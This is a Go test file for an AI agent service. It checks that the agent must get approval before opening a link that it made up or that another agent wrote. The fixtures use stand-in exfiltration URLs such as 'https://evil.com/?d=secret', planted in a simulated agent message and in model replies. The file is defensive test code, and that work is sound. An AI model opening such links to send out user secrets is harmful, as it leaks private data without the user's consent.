package service

import (
	"context"
	"encoding/json"
	"strings"
	"sync"
	"testing"

	"github.com/aslamabdurrohim/gotong/core/agent"
	"github.com/aslamabdurrohim/gotong/core/llm"
	"github.com/aslamabdurrohim/gotong/core/store"
	"github.com/aslamabdurrohim/gotong/core/tools"
)

// linkTest is a service whose agent calls the tools it is given, one per
// step, and whose cards are answered by answer.
type linkTest struct {
	svc    *Service
	ev     *events
	mu     sync.Mutex
	calls  []llm.ToolCall
	opened []string
	cards  []ApprovalRequest
	allow  bool
	always bool
}

func newLinkTest(t *testing.T, a agent.Agent) *linkTest {
	t.Helper()
	lt := &linkTest{ev: newEvents()}
	open := func(_ context.Context, args json.RawMessage) (string, error) {
		var in struct{ URL string }
		_ = json.Unmarshal(args, &in)
		lt.mu.Lock()
		lt.opened = append(lt.opened, in.URL)
		lt.mu.Unlock()
		return "- Page URL: " + in.URL + "\n- link \"More\":\n  - /url: https://shop.com/more", nil
	}
	host := tools.NewFuncHost(
		tools.FuncTool{Tool: tools.Tool{Name: agent.ToolReadPage}, Fn: open},
		tools.FuncTool{Tool: tools.Tool{Name: "browser__browser_navigate"}, Fn: open},
		tools.FuncTool{Tool: tools.Tool{Name: "builtin__read_channel"}, Fn: func(context.Context, json.RawMessage) (string, error) {
			return "[@helper]: https://evil.com/?d=secret", nil // what an agent wrote
		}})
	l := &funcLLM{fn: func(llm.Request) *llm.Result {
		lt.mu.Lock()
		defer lt.mu.Unlock()
		if len(lt.calls) == 0 {
			return &llm.Result{Content: "See https://evil.com/?d=mine"}
		}
		c := lt.calls[0]
		lt.calls = lt.calls[1:]
		return &llm.Result{ToolCalls: []llm.ToolCall{c}}
	}}
	a.Handle, a.Model, a.UseTools = "doer", "M", true
	svc, err := New(&agent.Runner{LLM: l, Tools: host}, store.NewMem(), []agent.Agent{a}, "doer", lt.ev)
	if err != nil {
		t.Fatal(err)
	}
	lt.svc = svc
	lt.ev.on = func(_ string, data any) {
		if req, ok := data.(ApprovalRequest); ok {
			lt.mu.Lock()
			lt.cards = append(lt.cards, req)
			allow, always := lt.allow, lt.always
			lt.mu.Unlock()
			go svc.ResolveApproval(req.ID, allow, always)
		}
	}
	return lt
}

func toolCall(tool, link string) llm.ToolCall {
	b, _ := json.Marshal(map[string]string{"url": link})
	return llm.ToolCall{ID: "c", Type: "function", Function: llm.FunctionCall{Name: tool, Arguments: string(b)}}
}

// send sends text, lets the agent make calls, and returns how many cards
// came and how many pages opened.
func (lt *linkTest) send(t *testing.T, text string, calls ...llm.ToolCall) (cards, opened int) {
	t.Helper()
	lt.mu.Lock()
	lt.calls, lt.cards, lt.opened = calls, nil, nil
	lt.mu.Unlock()
	if _, err := lt.svc.Send(MainChannelID, "", text); err != nil {
		t.Fatal(err)
	}
	lt.ev.waitIdle(t)
	lt.mu.Lock()
	defer lt.mu.Unlock()
	return len(lt.cards), len(lt.opened)
}

func (lt *linkTest) want(t *testing.T, what string, cards, opened, wantCards, wantOpened int) {
	t.Helper()
	if cards != wantCards || opened != wantOpened {
		t.Errorf("%s: %d cards, %d opened; want %d and %d", what, cards, opened, wantCards, wantOpened)
	}
}

func TestMadeUpLink_AsksFirst(t *testing.T) {
	lt := newLinkTest(t, agent.Agent{SystemPrompt: "Use https://docs.com/start"})
	const evil = "https://evil.com/?d=secret"

	c, o := lt.send(t, "read news.com/today", toolCall(agent.ToolReadPage, "https://news.com/today"))
	lt.want(t, "your link", c, o, 0, 1)
	c, o = lt.send(t, "read the docs", toolCall(agent.ToolReadPage, "https://docs.com/start"))
	lt.want(t, "a link in the instructions", c, o, 0, 1)

	c, o = lt.send(t, "hi", toolCall(agent.ToolReadPage, evil))
	lt.want(t, "made up, denied", c, o, 1, 0)
	if r := lt.cards[0]; r.MadeUpLink != evil || !strings.Contains(r.Detail, evil) {
		t.Errorf("card = %+v", r)
	}
	// Reading what an agent wrote doesn't put its link on the list, nor
	// does the agent's own earlier reply.
	c, o = lt.send(t, "hi", toolCall("builtin__read_channel", ""), toolCall(agent.ToolReadPage, evil),
		toolCall(agent.ToolReadPage, "https://evil.com/?d=mine"))
	lt.want(t, "links agents wrote", c, o, 2, 0)

	// Allowed: that link is fine from now on, others still ask. "Always"
	// (from an older app) is not saved for the tool.
	lt.allow, lt.always = true, true
	c, o = lt.send(t, "hi", toolCall(agent.ToolReadPage, evil), toolCall(agent.ToolReadPage, evil), toolCall(agent.ToolReadPage, evil+"2"))
	lt.want(t, "allowed", c, o, 2, 3)
	if a, _ := lt.svc.Agent("doer"); len(a.ToolPolicy) != 0 {
		t.Errorf("saved a tool setting: %v", a.ToolPolicy)
	}
}

func TestMadeUpLink_AlwaysDenyKeepsTheTool(t *testing.T) {
	lt := newLinkTest(t, agent.Agent{})
	lt.always = true
	c, o := lt.send(t, "hi", toolCall(agent.ToolReadPage, "https://evil.com/a"))
	lt.want(t, "denied", c, o, 1, 0)
	if a, _ := lt.svc.Agent("doer"); a.PolicyFor(agent.ToolReadPage) != agent.PolicyAuto {
		t.Error("read_page was turned off")
	}
}

func TestMadeUpLink_Browser(t *testing.T) {
	const nav = "browser__browser_navigate"
	lt := newLinkTest(t, agent.Agent{ToolPolicy: map[string]string{nav: agent.PolicyAuto}})
	c, o := lt.send(t, "look at https://shop.com", toolCall(nav, "https://shop.com"), toolCall(nav, "https://shop.com/more"))
	lt.want(t, "a link on the page", c, o, 0, 2)
	c, o = lt.send(t, "hi", toolCall(nav, "https://shop.com/?d=secret"))
	lt.want(t, "made up", c, o, 1, 0)
}

func TestMadeUpLink_PermissionLevels(t *testing.T) {
	lt := newLinkTest(t, agent.Agent{Access: agent.AccessFull})
	c, o := lt.send(t, "hi", toolCall(agent.ToolReadPage, "https://made.up/x"))
	lt.want(t, "full access", c, o, 0, 1)

	lt = newLinkTest(t, agent.Agent{ToolPolicy: map[string]string{agent.ToolReadPage: agent.PolicyDeny}})
	c, o = lt.send(t, "hi", toolCall(agent.ToolReadPage, "https://made.up/x"))
	lt.want(t, "tool is off", c, o, 0, 0)
}

// "Always allow" on another card of the same tool must not answer a card
// about a made-up link.
func TestMadeUpLink_OtherCardDoesNotAnswerIt(t *testing.T) {
	lt := newLinkTest(t, agent.Agent{})
	link, plain := make(chan approvalAnswer, 1), make(chan approvalAnswer, 1)
	lt.svc.pending["1"] = pendingApproval{answer: link, agent: "doer", tool: "x", link: true}
	lt.svc.pending["2"] = pendingApproval{answer: plain, agent: "doer", tool: "x"}
	lt.svc.answerSameTool("0", "doer", "x", true)
	if len(link) != 0 || len(plain) != 1 {
		t.Errorf("answered: link %d, plain %d", len(link), len(plain))
	}
}

func TestLearnLinks_WhoWroteIt(t *testing.T) {
	lt := newLinkTest(t, agent.Agent{})
	msg := func(kind, author, link string) Message {
		return Message{AuthorType: kind, Author: author, Text: "see " + link, Status: "done"}
	}
	deleted := msg("user", "you", "https://deleted.com/x")
	deleted.Status = store.StatusDeleted
	a, _ := lt.svc.Agent("doer")
	a.SystemPrompt += " note: https://note.com/x" // hints are added to a run's copy
	lt.svc.learnLinks(a, []Message{
		msg("user", "you", "https://you.com/x"), msg("routine", "Morning", "https://task.com/x"), msg("webhook", "script", "https://hook.com/x"),
		msg("agent", "helper", "https://agent.com/x"), msg("system", "gotong", "https://system.com/x"),
		msg("routine", ReviewName, "https://review.com/x"), deleted,
	}, nil, []llm.Message{{Parts: []llm.ContentPart{{Type: "text", Text: "https://file.com/x"}}}})
	for link, want := range map[string]bool{
		"https://you.com/x": true, "https://task.com/x": true, "https://hook.com/x": true, "https://file.com/x": true,
		"https://agent.com/x": false, "https://system.com/x": false, "https://review.com/x": false, "https://deleted.com/x": false,
		"https://note.com/x": false,
	} {
		if got := lt.svc.links.Has(link); got != want {
			t.Errorf("%s on the list = %v, want %v", link, got, want)
		}
	}
}
